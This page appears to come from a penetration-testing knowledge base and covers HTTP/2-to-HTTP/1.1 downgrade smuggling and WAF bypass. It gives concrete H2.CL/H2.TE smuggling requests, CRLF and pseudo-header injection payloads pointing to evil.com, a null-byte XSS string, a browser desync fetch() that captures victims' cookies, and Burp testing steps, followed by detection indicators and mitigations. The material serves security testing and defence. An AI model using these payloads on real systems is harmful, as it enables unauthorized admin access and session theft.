# HTTP/2 Smuggling and WAF Bypass

> **OWASP Mapping:** N/A -- Cross-cutting concern
> **OWASP Top 10:** N/A
> **CWE:** CWE-444 (Inconsistent Interpretation of HTTP Requests)
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

HTTP/2 introduces a binary framing layer that fundamentally changes how requests are structured compared to HTTP/1.1's text-based format. When a front-end server (CDN, WAF, or reverse proxy) speaks HTTP/2 to clients but downgrades to HTTP/1.1 when communicating with the backend, a translation layer is created. This translation layer is a rich source of vulnerabilities because the front-end and backend may interpret the same request differently.

HTTP/2 smuggling attacks are particularly dangerous because many WAFs were designed primarily for HTTP/1.1 inspection. Even WAFs that support HTTP/2 often have weaker or incomplete rule coverage for HTTP/2-specific features. The binary framing protocol allows behaviors that have no direct equivalent in HTTP/1.1, creating exploitation opportunities that are invisible to traditional security controls.

Detection risk is low because HTTP/2 smuggling requests appear as normal HTTP/2 traffic at the protocol level, and the malicious aspects are only apparent when examining the HTTP/1.1 translation.

---

## Technical Deep-Dive

### HTTP/2 vs HTTP/1.1: Key Differences for Exploitation

**HTTP/1.1 (text-based):**

```
POST /search HTTP/1.1\r\n
Host: target.com\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 13\r\n
\r\n
q=test&page=1
```

**HTTP/2 (binary framing):**

```
HEADERS frame:
  :method = POST
  :path = /search
  :authority = target.com
  content-type = application/x-www-form-urlencoded

DATA frame:
  q=test&page=1
```

Key differences that enable exploitation:

1. **No CRLF delimiters** -- HTTP/2 uses binary frames, so CRLF injection in headers is theoretically impossible at the protocol level, but the downgrade to HTTP/1.1 reintroduces them
2. **Pseudo-headers** -- `:method`, `:path`, `:scheme`, `:authority` replace the request line and Host header
3. **Header name case** -- HTTP/2 requires lowercase header names; HTTP/1.1 is case-insensitive
4. **No chunked encoding** -- HTTP/2 has its own framing; Transfer-Encoding is not used
5. **Multiplexing** -- Multiple requests share a single TCP connection via stream IDs

### H2.CL Smuggling (HTTP/2 Content-Length Desync)

In HTTP/2, the `content-length` header is technically redundant because DATA frame lengths define the body size. However, when the front-end downgrades to HTTP/1.1, it may preserve the `content-length` header without validating it against the actual DATA frame size.

**Attack scenario:**

```
# HTTP/2 request sent to front-end:
HEADERS frame:
  :method = POST
  :path = /search
  :authority = target.com
  content-type = application/x-www-form-urlencoded
  content-length = 0          # Claims body is empty

DATA frame (actual body):
GET /admin HTTP/1.1\r\n
Host: target.com\r\n
\r\n
```

**What happens:**

1. The WAF/front-end sees `content-length: 0` and may not inspect the body
2. The front-end downgrades to HTTP/1.1 and forwards both the header and the body
3. The backend receives the HTTP/1.1 request with `Content-Length: 0` but also sees the body data
4. The backend treats the excess data (`GET /admin...`) as the start of the next request
5. The smuggled `GET /admin` request is processed as if it came from the front-end's trusted IP

**Burp Repeater setup:**

1. Send request to Repeater
2. Toggle "HTTP/2" mode in the Inspector panel
3. Set `:method` to POST, add `content-length: 0` header
4. In the body, include the smuggled HTTP/1.1 request
5. Send and observe whether the smuggled request is processed

### H2.TE Smuggling (HTTP/2 Transfer-Encoding Desync)

HTTP/2 does not use Transfer-Encoding, and compliant front-ends should strip or reject it. However, some front-ends pass it through during the downgrade:

```
# HTTP/2 request:
HEADERS frame:
  :method = POST
  :path = /search
  :authority = target.com
  content-type = application/x-www-form-urlencoded
  transfer-encoding = chunked    # Invalid in HTTP/2 but may be forwarded

DATA frame:
0\r\n
\r\n
GET /admin HTTP/1.1\r\n
Host: target.com\r\n
\r\n
```

**What happens:**

1. Front-end downgrades to HTTP/1.1, preserving `Transfer-Encoding: chunked`
2. Backend sees chunked encoding, reads `0\r\n\r\n` as end of chunked body
3. The remaining data (`GET /admin...`) is treated as a new request

### HTTP/2 Header Manipulation

#### CRLF Injection in Header Values

HTTP/2's binary framing allows header values to contain characters that would be interpreted as delimiters in HTTP/1.1:

```
# HTTP/2 HEADERS frame with CRLF in header value:
HEADERS frame:
  :method = GET
  :path = /
  :authority = target.com
  x-custom = value\r\nTransfer-Encoding: chunked

# After downgrade to HTTP/1.1:
GET / HTTP/1.1
Host: target.com
X-Custom: value
Transfer-Encoding: chunked      # Injected header!
```

This allows injecting arbitrary HTTP/1.1 headers through HTTP/2 header values, because the front-end may not sanitize CRLF sequences in HTTP/2 header values before writing them into the HTTP/1.1 stream.

**Practical injection examples:**

```
# Inject a second Host header:
x-foo: bar\r\nHost: evil.com

# Inject Content-Length to cause desync:
x-foo: bar\r\nContent-Length: 100

# Inject cookies:
x-foo: bar\r\nCookie: admin=true
```

#### Pseudo-Header Abuse

HTTP/2 pseudo-headers (`:method`, `:path`, `:scheme`, `:authority`) are translated into the HTTP/1.1 request line and Host header. Manipulating these can produce unexpected HTTP/1.1 requests:

```
# Request line injection via :path:
:path = / HTTP/1.1\r\nHost: evil.com\r\n\r\nGET /admin

# If front-end naively concatenates:
# GET / HTTP/1.1\r\nHost: evil.com\r\n\r\nGET /admin HTTP/1.1

# Method override via :method:
:method = GET / HTTP/1.1\r\nHost: evil.com\r\n\r\nPOST

# :authority manipulation:
:authority = target.com\r\nX-Injected: header
```

#### Header Name Case Preservation

HTTP/2 mandates lowercase header names, but some front-ends may not enforce this. Sending mixed-case headers in HTTP/2 can bypass WAF rules that only match lowercase patterns:

```
# HTTP/2 with non-standard casing:
Transfer-Encoding: chunked     # Should be rejected as HTTP/2 requires lowercase
transfer-ENCODING: chunked     # Some front-ends may pass this through
```

#### Binary Data in Headers

HTTP/2 allows arbitrary byte values in header values (with some restrictions). This can be used to include null bytes, control characters, or binary data that confuses WAF inspection:

```
# Header with null byte:
x-custom: payload\x00<script>alert(1)</script>

# WAF may stop reading at null byte, backend may process full value
```

### HTTP/2 to HTTP/1.1 Downgrade Exploitation

The downgrade translation process itself creates opportunities:

**Request splitting via :path:**

```
# HTTP/2 request:
:method = GET
:path = /search?q=test HTTP/1.1\r\nHost: target.com\r\n\r\nGET /admin
:authority = target.com

# Naively translated to HTTP/1.1:
GET /search?q=test HTTP/1.1
Host: target.com

GET /admin HTTP/1.1     # Smuggled second request
Host: target.com
```

**Host header override:**

```
# HTTP/2 sends both :authority and host:
:authority = target.com
host = evil.com

# Some backends use :authority (translated to Host), others use the explicit host header
# This can cause routing confusion or cache poisoning
```

### Browser-Powered Desync Attacks

These attacks use a victim's browser as the HTTP/2 client, making the attack invisible to server-side detection since the requests come from a legitimate browser:

**Client-side desync (CSD):**

1. Attacker hosts a page that triggers a browser request to the vulnerable target
2. The browser sends an HTTP/2 request with a manipulated body
3. The front-end downgrades to HTTP/1.1
4. The desync causes the victim's next request to be prepended with attacker-controlled data

**Example attack flow:**

```javascript
// Attacker's page triggers a POST via fetch():
fetch('https://vulnerable-target.com/search', {
    method: 'POST',
    body: '0\r\n\r\nGET /account HTTP/1.1\r\nHost: vulnerable-target.com\r\nCookie: ',
    headers: {
        'Content-Type': 'application/x-www-form-urlencoded',
        'Transfer-Encoding': 'chunked'  // Browser may include this
    },
    mode: 'no-cors',
    credentials: 'include'
});

// Victim's browser sends the request over HTTP/2
// Front-end downgrades to HTTP/1.1
// Backend sees the smuggled request prefixed to the next legitimate request
// The victim's session cookie gets appended to the smuggled request's Cookie header
```

**Pause-based desync:**

Some servers have timeout behaviors that can be exploited:

1. Send an HTTP/2 request with a partial body
2. Pause before sending the rest
3. The server may timeout and treat the remaining data as a new request

### WAFs That Only Inspect HTTP/1.1 Traffic

Many WAFs and reverse proxies are deployed in architectures where:

1. **Client -> CDN (HTTP/2) -> WAF (HTTP/1.1) -> Backend**: WAF sees HTTP/1.1, but smuggled content may bypass if the CDN's downgrade is imperfect
2. **Client -> WAF (HTTP/2) -> Backend (HTTP/1.1)**: WAF processes HTTP/2 but may have fewer rules for HTTP/2-specific features
3. **Client -> CDN+WAF (HTTP/2) -> Backend (HTTP/1.1)**: The translation layer is within the WAF itself

**Testing approach:**

```
1. Confirm HTTP/2 support (ALPN negotiation, h2 in response)
2. Test if the front-end strips Transfer-Encoding from HTTP/2 requests
3. Test if CRLF in HTTP/2 header values survives downgrade
4. Test Content-Length discrepancy between HTTP/2 DATA frame and header
5. Test pseudo-header manipulation (:path with injected content)
6. Monitor for response splitting or queue poisoning symptoms
```

### Detecting Smuggling Success

**Indicators that smuggling is working:**

- Response to your request contains content from a different endpoint
- Response status code doesn't match the requested endpoint
- Another user's response data appears in your response (connection pooling)
- Timeout behavior changes (partial request held open)
- Error messages referencing malformed requests downstream

**Confirming with reflected techniques:**

```
# Smuggle a request to a reflected endpoint:
# If the response to your next normal request reflects the smuggled content,
# the desync is confirmed.

# Smuggled request:
GET /search?q=SMUGGLED_MARKER HTTP/1.1
Host: target.com

# Next normal request:
GET / HTTP/1.1
Host: target.com

# If response contains "SMUGGLED_MARKER", smuggling is confirmed
```

### Burp Suite HTTP/2 Testing

**HTTP Request Smuggler Extension:**

1. Install from BApp Store
2. Right-click on a request in Proxy history
3. Select "HTTP Request Smuggler" > "Smuggle probe"
4. The extension tests multiple smuggling vectors automatically
5. Results appear in the Dashboard/Alerts tab

**Repeater HTTP/2 Toggle:**

1. Send request to Repeater
2. In the Request panel, click the protocol toggle (HTTP/1.1 | HTTP/2)
3. Switch to HTTP/2 mode
4. Use the Inspector panel to manipulate pseudo-headers individually
5. Add headers with CRLF characters using the hex editor view

**Scanner Smuggling Checks:**

Burp Scanner's active scanning includes HTTP request smuggling checks:

1. Enable "HTTP request smuggling" in scan configuration
2. Run active scan against the target
3. Review smuggling findings in the Target tab

**Manual Testing Steps:**

```
1. Send baseline HTTP/2 request to /
2. Add content-length: 0 with a body containing a smuggled request
3. Send and check if the smuggled request is reflected
4. Try CRLF in header values: add x-test: foo\r\nInjected: header
5. Manipulate :path pseudo-header to include HTTP/1.1 syntax
6. Test with Transfer-Encoding header (should be rejected but may not be)
```

### HTTP/2 Request Tunneling

If direct HTTP/2 smuggling fails, request tunneling may work. This involves using HTTP/2 CONNECT or similar mechanisms to tunnel a raw HTTP/1.1 request:

```
# HTTP/2 CONNECT to establish a tunnel:
:method = CONNECT
:authority = internal-backend:80

# After tunnel establishment, send raw HTTP/1.1:
GET /admin HTTP/1.1
Host: internal-backend
Cookie: admin=true
```

This technique can access internal services that are only reachable from the front-end's network.

---

## Detection & Mitigation Awareness

**Detection indicators:**

- HTTP/2 requests with `content-length` values that don't match DATA frame sizes
- HTTP/2 requests containing `transfer-encoding` headers (invalid per HTTP/2 spec)
- CRLF sequences (`\r\n`) in HTTP/2 header values
- Unusual pseudo-header values (`:path` containing spaces, CRLF, or HTTP/1.1 syntax)
- Backend log entries showing malformed or unexpected requests
- Response queue anomalies (users receiving other users' responses)

**Effective mitigations:**

- Strip or reject HTTP/2 requests with `Transfer-Encoding` headers
- Validate `content-length` against actual DATA frame size during downgrade
- Sanitize CRLF sequences in all header values during HTTP/2 to HTTP/1.1 translation
- Strictly validate pseudo-header values (reject any containing spaces, CRLF, or non-URL characters)
- Use the same HTTP version end-to-end (avoid downgrade entirely)
- Keep reverse proxy and WAF software updated (many smuggling vectors have vendor-specific patches)
- Implement request ID tracing to detect response queue poisoning

---

## Cross-References

- [HTTP Request Smuggling](../08-server-side-attacks/http-request-smuggling.md) -- HTTP/1.1 smuggling techniques (CL.TE, TE.CL, TE.TE)
- [WAF Identification](waf-identification.md) -- Identify whether WAF supports HTTP/2 inspection
- [Filter Circumvention](filter-circumvention.md) -- HTTP/1.1 protocol-level bypass techniques

---

## References

- CWE-444: https://cwe.mitre.org/data/definitions/444.html
- PortSwigger HTTP/2 Request Smuggling: https://portswigger.net/research/http2
- PortSwigger Browser-Powered Desync: https://portswigger.net/research/browser-powered-desync-attacks
- James Kettle - HTTP/2: The Sequel is Always Worse (DEF CON 29): https://www.youtube.com/watch?v=rHxVVeM9R-M
- RFC 9113 (HTTP/2): https://www.rfc-editor.org/rfc/rfc9113
- HTTP Request Smuggler Burp Extension: https://portswigger.net/bappstore/aaaa60ef945341e8a450217a54a11646
